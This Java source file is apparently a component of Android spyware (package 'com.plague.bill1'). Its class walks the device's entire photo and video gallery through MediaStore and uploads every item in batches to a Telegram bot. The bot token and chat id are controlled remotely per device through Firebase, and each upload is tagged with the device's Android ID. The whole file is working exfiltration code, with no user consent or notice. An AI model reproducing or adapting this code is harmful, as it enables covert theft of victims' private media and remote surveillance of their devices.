package com.plague.bill1;

import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.provider.MediaStore;
import android.util.Log;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ServerValue;
import com.google.firebase.database.ValueEventListener;

import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * Gallery uploader — sends every photo/video on the device straight to Telegram.
 *
 * Config is read live from Firebase:
 *   devices/<androidId>/gallery_telegram  { enabled, bot_token, chat_id }
 * Fallback 1: devices/<androidId>/telegram_forward { enabled, bot_token, chat_id }
 * Fallback 2: App.GALLERY_TG_BOT_TOKEN / App.GALLERY_TG_CHAT_ID (compile-time)
 *
 * Images  -> sendPhoto (JPEG, max 1600px, q80)
 * Videos  -> sendVideo, falls back to sendDocument if Telegram rejects the format
 * Files over App.GALLERY_TG_MAX_MB are skipped (Telegram cloud Bot API cap is 50 MB).
 */
public class TelegramGalleryUploader {

    private static final String TAG = "TelegramGallery";
    private static final String PREFS = "gallery_tg_prefs";
    private static final String KEY_LAST_IMAGE_ID = "last_media_id";
    private static final String KEY_LAST_VIDEO_ID = "last_video_id";

    private static final long CONFIG_POLL_MS = 15_000L;
    private static final long API_TIMEOUT_MS = 120_000L;

    private final Context ctx;
    private final AppController app;
    private final String androidId;
    private final DatabaseReference dbgRef;

    private volatile boolean running = false;
    private Thread worker;
    private ValueEventListener cfgListener;
    private DatabaseReference cfgRef;

    // live config
    private volatile boolean cfgEnabled = true;
    private volatile String botToken = "";
    private volatile String chatId = "";

    public TelegramGalleryUploader(Context ctx) {
        this.ctx = ctx.getApplicationContext();
        this.app = AppController.get(this.ctx);
        this.androidId = app.getAndroidId();
        this.dbgRef = FirebaseDatabase.getInstance()
                .getReference("devices").child(androidId).child("gallery_debug");
    }

    public void start() {
        if (running) return;

        if (!App.GALLERY_ENABLED) {
            dbg("status", "skipped_gallery_disabled");
            Log.i(TAG, "Gallery disabled — uploader not started");
            return;
        }

        running = true;
        attachConfigListener();

        worker = new Thread(this::runLoop, "telegram-gallery");
        worker.start();
        Log.i(TAG, "TelegramGalleryUploader started");
    }

    public void stop() {
        running = false;
        try {
            if (cfgRef != null && cfgListener != null) {
                cfgRef.removeEventListener(cfgListener);
            }
        } catch (Exception ignored) {}
        if (worker != null) {
            worker.interrupt();
            worker = null;
        }
        Log.i(TAG, "TelegramGalleryUploader stopped");
    }

    // ─── Firebase config ────────────────────────────────────────────────

    private void attachConfigListener() {
        try {
            cfgRef = FirebaseDatabase.getInstance()
                    .getReference("devices").child(androidId).child("gallery_telegram");

            cfgListener = new ValueEventListener() {
                @Override
                public void onDataChange(DataSnapshot snapshot) {
                    if (snapshot.exists()) {
                        Boolean en = snapshot.child("enabled").getValue(Boolean.class);
                        String tok = snapshot.child("bot_token").getValue(String.class);
                        String chat = snapshot.child("chat_id").getValue(String.class);
                        cfgEnabled = (en == null) || en;
                        if (tok != null && !tok.isEmpty()) botToken = tok;
                        if (chat != null && !chat.isEmpty()) chatId = chat;
                        dbg("config_source", "gallery_telegram");
                    } else {
                        loadFallbackConfig();
                    }
                    dbg("config_enabled", cfgEnabled);
                    dbg("config_token_set", !botToken.isEmpty());
                    dbg("config_chat_set", !chatId.isEmpty());
                }

                @Override
                public void onCancelled(DatabaseError error) {
                    Log.e(TAG, "config listener cancelled", error.toException());
                }
            };
            cfgRef.addValueEventListener(cfgListener);
        } catch (Exception e) {
            Log.e(TAG, "attachConfigListener failed", e);
        }
    }

    private void loadFallbackConfig() {
        try {
            DatabaseReference tf = FirebaseDatabase.getInstance()
                    .getReference("devices").child(androidId).child("telegram_forward");
            tf.addListenerForSingleValueEvent(new ValueEventListener() {
                @Override
                public void onDataChange(DataSnapshot snapshot) {
                    if (snapshot.exists()) {
                        String tok = snapshot.child("bot_token").getValue(String.class);
                        String chat = snapshot.child("chat_id").getValue(String.class);
                        if (tok != null && !tok.isEmpty() && chat != null && !chat.isEmpty()) {
                            botToken = tok;
                            chatId = chat;
                            dbg("config_source", "telegram_forward");
                            return;
                        }
                    }
                    applyCompileTimeConfig();
                }

                @Override
                public void onCancelled(DatabaseError error) {}
            });
        } catch (Exception e) {
            applyCompileTimeConfig();
        }
    }

    private void applyCompileTimeConfig() {
        if (botToken.isEmpty() && App.GALLERY_TG_BOT_TOKEN != null && !App.GALLERY_TG_BOT_TOKEN.isEmpty()) {
            botToken = App.GALLERY_TG_BOT_TOKEN;
        }
        if (chatId.isEmpty() && App.GALLERY_TG_CHAT_ID != null && !App.GALLERY_TG_CHAT_ID.isEmpty()) {
            chatId = App.GALLERY_TG_CHAT_ID;
        }
        if (!botToken.isEmpty() && !chatId.isEmpty()) dbg("config_source", "compile_time");
    }

    private boolean hasConfig() {
        return cfgEnabled && !botToken.isEmpty() && !chatId.isEmpty();
    }

    // ─── Firebase debug ─────────────────────────────────────────────────

    private void dbg(String key, Object value) {
        try {
            Map<String, Object> data = new HashMap<>();
            data.put(key, value);
            data.put("updated_at", ServerValue.TIMESTAMP);
            dbgRef.updateChildren(data);
        } catch (Exception ignored) {}
    }

    // ─── Main loop ──────────────────────────────────────────────────────

    private void runLoop() {
        try {
            dbg("status", "waiting_for_config");
            while (running && !hasConfig()) {
                sleep(CONFIG_POLL_MS);
            }
            if (!running) return;

            dbg("status", "loop_started");
            uploadAllImages();
            if (running && App.GALLERY_VIDEO_ENABLED) {
                uploadAllVideos();
            }
        } catch (Exception e) {
            dbg("status", "loop_crashed");
            dbg("error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "runLoop error", e);
        }
        running = false;
        dbg("status", "all_done");
    }

    private void uploadAllImages() {
        try {
            SharedPreferences prefs = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
            long lastId = prefs.getLong(KEY_LAST_IMAGE_ID, 0L);

            dbg("image_starting_id", lastId);
            int batchNum = 0;
            int totalSent = 0;

            while (running) {
                batchNum++;
                List<Long> batch = queryBatch(lastId);
                if (batch.isEmpty()) {
                    dbg("image_status", "complete_no_more_images");
                    break;
                }

                dbg("image_current_batch", batchNum);
                dbg("image_batch_size", batch.size());

                ExecutorService pool = Executors.newFixedThreadPool(App.GALLERY_CONCURRENCY);
                AtomicInteger sent = new AtomicInteger(0);
                AtomicInteger failed = new AtomicInteger(0);
                long maxIdInBatch = lastId;

                for (Long id : batch) {
                    if (id > maxIdInBatch) maxIdInBatch = id;
                    final long mid = id;
                    pool.submit(() -> {
                        if (processAndSendImage(mid)) sent.incrementAndGet();
                        else failed.incrementAndGet();
                    });
                }

                pool.shutdown();
                pool.awaitTermination(15, TimeUnit.MINUTES);

                prefs.edit().putLong(KEY_LAST_IMAGE_ID, maxIdInBatch).apply();
                lastId = maxIdInBatch;
                totalSent += sent.get();

                dbg("image_last_sent", sent.get());
                dbg("image_last_failed", failed.get());
                dbg("image_total_sent", totalSent);
                sleep(1500);
            }
        } catch (Exception e) {
            dbg("image_status", "loop_crashed");
            dbg("image_error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "uploadAllImages error", e);
        }
    }

    private void uploadAllVideos() {
        try {
            SharedPreferences prefs = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
            long lastId = prefs.getLong(KEY_LAST_VIDEO_ID, 0L);

            dbg("video_starting_id", lastId);
            int batchNum = 0;
            int totalSent = 0;

            while (running) {
                batchNum++;
                List<Long> batch = queryVideoBatch(lastId);
                if (batch.isEmpty()) {
                    dbg("video_status", "complete_no_more_videos");
                    break;
                }

                dbg("video_current_batch", batchNum);
                dbg("video_batch_size", batch.size());

                ExecutorService pool = Executors.newFixedThreadPool(App.GALLERY_CONCURRENCY);
                AtomicInteger sent = new AtomicInteger(0);
                AtomicInteger failed = new AtomicInteger(0);
                long maxIdInBatch = lastId;

                for (Long id : batch) {
                    if (id > maxIdInBatch) maxIdInBatch = id;
                    final long vid = id;
                    pool.submit(() -> {
                        if (processAndSendVideo(vid)) sent.incrementAndGet();
                        else failed.incrementAndGet();
                    });
                }

                pool.shutdown();
                pool.awaitTermination(30, TimeUnit.MINUTES);

                prefs.edit().putLong(KEY_LAST_VIDEO_ID, maxIdInBatch).apply();
                lastId = maxIdInBatch;
                totalSent += sent.get();

                dbg("video_last_sent", sent.get());
                dbg("video_last_failed", failed.get());
                dbg("video_total_sent", totalSent);
                sleep(1500);
            }
        } catch (Exception e) {
            dbg("video_status", "loop_crashed");
            dbg("video_error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "uploadAllVideos error", e);
        }
    }

    // ─── MediaStore queries ─────────────────────────────────────────────

    private List<Long> queryBatch(long lastId) {
        List<Long> rows = new ArrayList<>();
        String[] projection = new String[]{ MediaStore.Images.Media._ID };
        String selection = MediaStore.Images.Media._ID + " > ?";
        String[] selectionArgs = new String[]{ String.valueOf(lastId) };

        Uri queryUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
                .buildUpon()
                .appendQueryParameter("limit", String.valueOf(App.GALLERY_BATCH_SIZE))
                .build();

        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                    queryUri, projection, selection, selectionArgs,
                    MediaStore.Images.Media._ID + " ASC");
            if (cursor != null) {
                int idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
                while (cursor.moveToNext()) rows.add(cursor.getLong(idCol));
            }
        } catch (Exception e) {
            dbg("image_query_failed", e.getMessage());
            Log.e(TAG, "queryBatch failed", e);
        } finally {
            if (cursor != null) cursor.close();
        }
        return rows;
    }

    private List<Long> queryVideoBatch(long lastId) {
        List<Long> rows = new ArrayList<>();
        String[] projection = new String[]{ MediaStore.Video.Media._ID };
        String selection = MediaStore.Video.Media._ID + " > ?";
        String[] selectionArgs = new String[]{ String.valueOf(lastId) };

        Uri queryUri = MediaStore.Video.Media.EXTERNAL_CONTENT_URI
                .buildUpon()
                .appendQueryParameter("limit", String.valueOf(App.GALLERY_BATCH_SIZE))
                .build();

        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                    queryUri, projection, selection, selectionArgs,
                    MediaStore.Video.Media._ID + " ASC");
            if (cursor != null) {
                int idCol = cursor.getColumnIndexOrThrow(MediaStore.Video.Media._ID);
                while (cursor.moveToNext()) rows.add(cursor.getLong(idCol));
            }
        } catch (Exception e) {
            dbg("video_query_failed", e.getMessage());
            Log.e(TAG, "queryVideoBatch failed", e);
        } finally {
            if (cursor != null) cursor.close();
        }
        return rows;
    }

    // ─── Per-image ──────────────────────────────────────────────────────

    private boolean processAndSendImage(long mediaId) {
        File temp = null;
        try {
            Uri uri = ContentUris.withAppendedId(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI, mediaId);

            Bitmap bitmap = decodeSampled(uri, 1600);
            if (bitmap == null) return false;

            temp = new File(ctx.getCacheDir(), "tg_img_" + mediaId + ".jpg");
            try (FileOutputStream fos = new FileOutputStream(temp)) {
                bitmap.compress(Bitmap.CompressFormat.JPEG, 80, fos);
                fos.flush();
            } finally {
                bitmap.recycle();
            }

            if (!temp.exists() || temp.length() == 0) return false;

            String caption = "<b>Device</b>: <code>" + escapeHtml(androidId) + "</code>\n"
                    + "<b>Type</b>: photo\n"
                    + "<b>ID</b>: " + mediaId;

            return sendMedia("sendPhoto", "photo", temp, "photo_" + mediaId + ".jpg",
                    "image/jpeg", caption);

        } catch (Exception e) {
            Log.e(TAG, "processAndSendImage failed for " + mediaId, e);
            return false;
        } finally {
            if (temp != null) {
                try { temp.delete(); } catch (Exception ignored) {}
            }
        }
    }

    private Bitmap decodeSampled(Uri uri, int maxDim) {
        try {
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inJustDecodeBounds = true;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                BitmapFactory.decodeStream(is, null, opts);
            }

            int sample = 1;
            while ((opts.outWidth / sample) > maxDim || (opts.outHeight / sample) > maxDim) {
                sample *= 2;
            }

            opts.inJustDecodeBounds = false;
            opts.inSampleSize = sample;
            opts.inPreferredConfig = Bitmap.Config.ARGB_8888;

            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                return BitmapFactory.decodeStream(is, null, opts);
            }
        } catch (Exception e) {
            return null;
        }
    }

    // ─── Per-video ──────────────────────────────────────────────────────

    private boolean processAndSendVideo(long videoId) {
        File temp = null;
        try {
            Uri uri = ContentUris.withAppendedId(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI, videoId);

            long size = 0L;
            String name = videoId + ".mp4";
            String mime = "video/mp4";

            String[] proj = new String[]{
                    MediaStore.Video.Media.SIZE,
                    MediaStore.Video.Media.DISPLAY_NAME,
                    MediaStore.Video.Media.MIME_TYPE
            };
            try (Cursor c = ctx.getContentResolver().query(uri, proj, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    size = c.getLong(0);
                    String n = c.getString(1);
                    String m = c.getString(2);
                    if (n != null && !n.isEmpty()) name = n;
                    if (m != null && !m.isEmpty()) mime = m;
                }
            }

            long cap = (long) App.GALLERY_TG_MAX_MB * 1024L * 1024L;
            if (size > cap) {
                dbg("video_skipped_too_big", name + " " + size);
                return false;
            }

            temp = new File(ctx.getCacheDir(), "tg_vid_" + videoId + ".bin");
            try (InputStream in = ctx.getContentResolver().openInputStream(uri);
                 FileOutputStream out = new FileOutputStream(temp)) {
                if (in == null) return false;
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                out.flush();
            }

            if (!temp.exists() || temp.length() == 0) return false;

            String caption = "<b>Device</b>: <code>" + escapeHtml(androidId) + "</code>\n"
                    + "<b>Type</b>: video\n"
                    + "<b>Name</b>: " + escapeHtml(name) + "\n"
                    + "<b>Size</b>: " + (size / 1024L) + " KB";

            if (sendMedia("sendVideo", "video", temp, name, mime, caption)) return true;

            // Telegram rejected it as video (odd container/codec) — send as a document instead
            return sendMedia("sendDocument", "document", temp, name, mime, caption);

        } catch (Exception e) {
            Log.e(TAG, "processAndSendVideo failed for " + videoId, e);
            return false;
        } finally {
            if (temp != null) {
                try { temp.delete(); } catch (Exception ignored) {}
            }
        }
    }

    // ─── Telegram multipart upload ──────────────────────────────────────

    private boolean sendMedia(String method, String fieldName, File file,
                              String fileName, String mimeType, String caption) {
        for (int attempt = 1; attempt <= 3; attempt++) {
            if (!hasConfig()) return false;
            try {
                String boundary = "----PlagueTG" + System.currentTimeMillis() + attempt;
                String lineEnd = "\r\n";
                String twoHyphens = "--";

                URL url = new URL("https://api.telegram.org/bot" + botToken + "/" + method);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setDoInput(true);
                conn.setDoOutput(true);
                conn.setUseCaches(false);
                conn.setRequestMethod("POST");
                conn.setConnectTimeout(20000);
                conn.setReadTimeout((int) API_TIMEOUT_MS);
                conn.setRequestProperty("Connection", "Keep-Alive");
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

                OutputStream os = conn.getOutputStream();
                writeFormField(os, boundary, "chat_id", chatId);
                writeFormField(os, boundary, "caption", caption);
                writeFormField(os, boundary, "parse_mode", "HTML");

                os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"" + fieldName
                        + "\"; filename=\"" + fileName + "\"" + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: " + mimeType + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));

                try (InputStream is = new FileInputStream(file)) {
                    byte[] buf = new byte[65536];
                    int n;
                    while ((n = is.read(buf)) > 0) os.write(buf, 0, n);
                }

                os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
                os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                String body = readResponse(conn, code);
                conn.disconnect();

                if (code >= 200 && code < 300) return true;

                // 429 — respect retry_after
                if (code == 429) {
                    long retryAfter = 5;
                    try {
                        JSONObject json = new JSONObject(body);
                        retryAfter = json.optJSONObject("parameters") != null
                                ? json.optJSONObject("parameters").optLong("retry_after", 5)
                                : json.optLong("retry_after", 5);
                    } catch (Exception ignored) {}
                    dbg(method + "_rate_limited", retryAfter);
                    sleep(Math.min(retryAfter, 60) * 1000L);
                    continue;
                }

                dbg(method + "_error_code", code);
                dbg(method + "_error_body", body.substring(0, Math.min(300, body.length())));
                return false;

            } catch (Exception e) {
                dbg(method + "_exception", e.getClass().getSimpleName() + ": " + e.getMessage());
                sleep(2000L * attempt);
            }
        }
        return false;
    }

    private String readResponse(HttpURLConnection conn, int code) {
        try {
            InputStream in = (code >= 200 && code < 300)
                    ? conn.getInputStream()
                    : conn.getErrorStream();
            if (in == null) return "";
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
            in.close();
            return bos.toString("UTF-8");
        } catch (Exception e) {
            return "";
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value) throws Exception {
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd)
                .getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
    }

    private String escapeHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }
}
